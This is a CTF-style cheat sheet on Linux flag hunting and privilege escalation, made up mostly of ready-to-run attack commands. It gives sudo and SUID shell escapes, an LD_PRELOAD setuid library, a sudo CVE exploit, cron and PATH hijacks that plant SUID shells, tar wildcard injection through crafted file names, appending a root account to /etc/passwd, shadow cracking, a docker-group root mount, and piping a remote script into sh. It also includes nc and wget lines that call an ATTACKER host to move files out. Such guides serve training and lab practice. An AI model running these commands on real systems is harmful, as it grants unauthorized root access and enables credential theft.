---
title: Linux command-line tricks and privilege escalation basics (sudo -l, SUID, capabilities, cron, PATH hijack, GTFOBins)
category: misc
tags: [linux, privesc, privilege-escalation, gtfobins, sudo, sudo-l, nopasswd, suid, sgid, find-perm-4000, capabilities, getcap, cap_setuid, cron, crontab, pspy, path-hijack, ld_preload, library-hijack, python-path, writable-passwd, shadow, docker-group, lxd, disk-group, nfs-no_root_squash, linpeas, linenum, lse, find, grep, flag-hunting, shell-stabilization]
sources: [https://gtfobins.github.io/, https://github.com/peass-ng/PEASS-ng, https://github.com/DominicBreuker/pspy, https://book.hacktricks.xyz/linux-hardening/privilege-escalation, https://github.com/swisskyrepo/PayloadsAllTheThings, https://github.com/zernanvash/cheatsheet, https://github.com/diego-treitos/linux-smart-enumeration]
---
# Linux CLI tricks and privilege escalation

Misc challenges often give SSH access as a low user: "the flag is in /root/flag.txt" or "find the hidden file". Enumerate, then match findings to GTFOBins.

## Flag hunting and file-finding one-liners
**When you see:** "the flag is somewhere on this box", huge directory trees, hidden files, a file with a specific size/owner/time.
**Try:**
```bash
find / -name '*flag*' 2>/dev/null
find / -type f -newer /etc/hostname -not -path '/proc/*' 2>/dev/null | head      # recently modified
find / -size 33c 2>/dev/null                                                     # exact size (bytes)
find / -user bandit7 -group bandit6 -size 33c 2>/dev/null                        # OverTheWire style
grep -RIl 'flag{' / 2>/dev/null ; grep -RaoE '[A-Za-z0-9]+\{[^}]{4,}\}' /home /opt /var/www 2>/dev/null
ls -la ; ls -laR ~ ; cat .bash_history .*rc
sort data.txt | uniq -u                      # the only unique line
strings -n 8 data.bin | grep -i flag
file * ; xxd f | head
diff a.txt b.txt ; comm -3 <(sort a) <(sort b)
tar xf f.tar ; for i in $(seq 50); do f=$(ls); case $(file -b "$f") in *gzip*) mv "$f" x.gz; gunzip x.gz;; *bzip2*) mv "$f" x.bz2; bunzip2 x.bz2;; *POSIX\ tar*) tar xf "$f" && rm "$f";; *) break;; esac; done   # nested archives
getfattr -d -m - file ; lsattr file          # extended attributes can hide data
```
**Pitfalls:** files named `-` or with spaces: `cat ./-`, `cat -- '--spaces in name--'`. Flags in environment variables (`env`, `/proc/*/environ`) or in process command lines (`ps auxww`).
**Sources:** https://github.com/zernanvash/cheatsheet (Linux Attack Path, Linux Text Processing)

## Enumeration: what to run first
**When you see:** a fresh low-privilege shell.
**Try:**
```bash
id; whoami; hostname; uname -a; cat /etc/os-release
sudo -l                                        # #1 most common CTF privesc
find / -perm -4000 -type f 2>/dev/null         # SUID
find / -perm -2000 -type f 2>/dev/null         # SGID
getcap -r / 2>/dev/null                        # capabilities
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron 2>/dev/null
ps auxww; ss -tulpn                            # internal services (mysql on 127.0.0.1, web admin panels)
ls -la /home/* /opt /srv /var/backups /tmp 2>/dev/null
find / -writable -type f -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | head -50
# automated
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh     # or upload linpeas.sh
./pspy64                                       # watch root cron/processes without root
```
**Pitfalls:** no internet on target: transfer tools with `python3 -m http.server` on your box + `wget`/`curl`, or `scp`. linpeas output is long; read the red/yellow highlights first.
**Sources:** https://github.com/peass-ng/PEASS-ng , https://github.com/DominicBreuker/pspy

## sudo -l abuse (NOPASSWD, GTFOBins, env_keep, wildcards)
**When you see:** `(root) NOPASSWD: /usr/bin/vim` or any binary, `env_keep+=LD_PRELOAD`, `(ALL, !root)`, a script path with a wildcard.
**Try:** look up the binary on GTFOBins "Sudo" section. Common ones:
```bash
sudo vim -c ':!/bin/sh'          ; sudo less /etc/hosts  then !sh
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
sudo zip /tmp/x.zip /etc/hosts -T -TT 'sh #'
sudo git -p help config   then !/bin/sh
sudo env /bin/sh ; sudo perl -e 'exec "/bin/sh";' ; sudo nmap --interactive (old) ; sudo man man then !sh
sudo tee -a /etc/sudoers <<< 'user ALL=(ALL) NOPASSWD:ALL'
sudo -u#-1 /bin/bash             # CVE-2019-14287 when rule is (ALL, !root) and sudo < 1.8.28
```
LD_PRELOAD kept:
```c
// x.c : gcc -fPIC -shared -nostartfiles -o /tmp/x.so x.c
#include <stdlib.h>
#include <unistd.h>
void _init(){ unsetenv("LD_PRELOAD"); setgid(0); setuid(0); system("/bin/sh"); }
```
`sudo LD_PRELOAD=/tmp/x.so <allowed-binary>`
**Pitfalls:** check `sudo --version` for known CVEs (Baron Samedit CVE-2021-3156 for 1.8.2-1.8.31p2 / 1.9.0-1.9.5p1). Scripts allowed via sudo may themselves call relative binaries (PATH hijack) or import writable Python modules.
**Sources:** https://gtfobins.github.io/ , https://book.hacktricks.xyz/linux-hardening/privilege-escalation

## SUID / SGID binaries
**When you see:** unusual SUID files (`/usr/bin/find`, `/usr/bin/python3`, `/usr/local/bin/backup`, custom binaries in /opt).
**Try:** GTFOBins "SUID" section; preserve privileges with `-p` for shells.
```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
/usr/bin/bash -p
/usr/bin/python3 -c 'import os; os.execl("/bin/sh","sh","-p")'
/usr/bin/cp /etc/passwd /tmp/p; # edit, then cp back if cp is SUID
/usr/bin/base64 /root/flag.txt | base64 -d     # file read binaries: base64, xxd, cat, less, head, tail, dd, diff, openssl
```
Custom SUID binary: `strings ./bin`, `ltrace ./bin` - look for `system("cat ...")` without absolute paths (PATH hijack), format strings, or buffer overflows.
**Pitfalls:** dash/bash drop privileges unless `-p`; `sh` on Ubuntu is dash.
**Sources:** https://gtfobins.github.io/

## Linux capabilities
**When you see:** `getcap -r /` output like `/usr/bin/python3.8 = cap_setuid+ep`, `cap_dac_read_search`, `cap_dac_override`, `cap_sys_admin`, `cap_net_raw` (tcpdump sniffing).
**Try:**
```bash
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'     # cap_setuid
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
tar -cvf shadow.tar /etc/shadow && tar -xvf shadow.tar                   # cap_dac_read_search on tar
```
**Pitfalls:** `+ep` means effective+permitted; check which binary carries it, then GTFOBins "Capabilities" section.
**Sources:** https://gtfobins.github.io/ , https://book.hacktricks.xyz/linux-hardening/privilege-escalation

## Cron jobs and PATH hijacking
**When you see:** `/etc/crontab` entry running a script as root every minute; pspy shows `/bin/sh -c backup.sh`; script uses `tar *` in a writable dir, or calls `cp`/`date` without full path.
**Try:**
```bash
ls -la /path/to/script.sh                             # writable? append a payload
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /path/to/script.sh ; sleep 60; /tmp/rb -p
# PATH hijack (cron PATH line or sudo script calling 'tar' relatively)
echo -e '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb' > /tmp/tar; chmod +x /tmp/tar; export PATH=/tmp:$PATH
# tar wildcard injection in a writable dir: 'cd /dir && tar czf /backup.tgz *'
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > /dir/x.sh
touch /dir/--checkpoint=1 '/dir/--checkpoint-action=exec=sh x.sh'
```
**Pitfalls:** cron uses its own PATH (first line of /etc/crontab); only directories listed there (and writable by you) can be hijacked.
**Sources:** https://github.com/zernanvash/cheatsheet (Linux Attack Path) , https://book.hacktricks.xyz/linux-hardening/privilege-escalation

## Writable files, groups, and containers (passwd, shadow, docker, lxd, disk, NFS)
**When you see:** `/etc/passwd` writable; readable `/etc/shadow` or backups (`/var/backups/shadow.bak`); `id` shows `docker`, `lxd`, `disk`, `adm`, `video` groups; NFS export with `no_root_squash`.
**Try:**
```bash
openssl passwd -1 -salt x pass123        # then append: r00t:<hash>:0:0::/root:/bin/bash  to /etc/passwd ; su r00t
unshadow passwd shadow > h; john h --wordlist=rockyou.txt
docker run -v /:/mnt --rm -it alpine chroot /mnt sh          # docker group = root
debugfs /dev/sda1  -> cat /root/flag.txt                      # disk group
grep -R pass /var/log 2>/dev/null                              # adm group reads logs
# NFS no_root_squash: on attacker as root, mount share, copy bash, chmod +s, run on target with -p
```
**Pitfalls:** lxd group needs an image import (alpine builder) then `security.privileged=true` container mounting `/`.
**Sources:** https://book.hacktricks.xyz/linux-hardening/privilege-escalation , https://github.com/swisskyrepo/PayloadsAllTheThings

## Shell stabilization and file transfer
**When you see:** a dumb reverse shell without tab completion, `su`/`sudo` complain "must be run from a terminal".
**Try:**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'     # then Ctrl-Z
stty raw -echo; fg ; export TERM=xterm ; stty rows 40 cols 160
script -qc /bin/bash /dev/null                       # if no python
# transfer
python3 -m http.server 8000 ; wget http://ATTACKER:8000/linpeas.sh -O /tmp/l.sh
nc -lvnp 9001 > out.bin   /   nc ATTACKER 9001 < file
base64 -w0 file   # copy-paste through the terminal when nothing else works
```
**Pitfalls:** /tmp may be `noexec`; use /dev/shm or run scripts via `sh script.sh`.
**Sources:** https://github.com/zernanvash/cheatsheet (Linux Attack Path: Shell Stabilization)
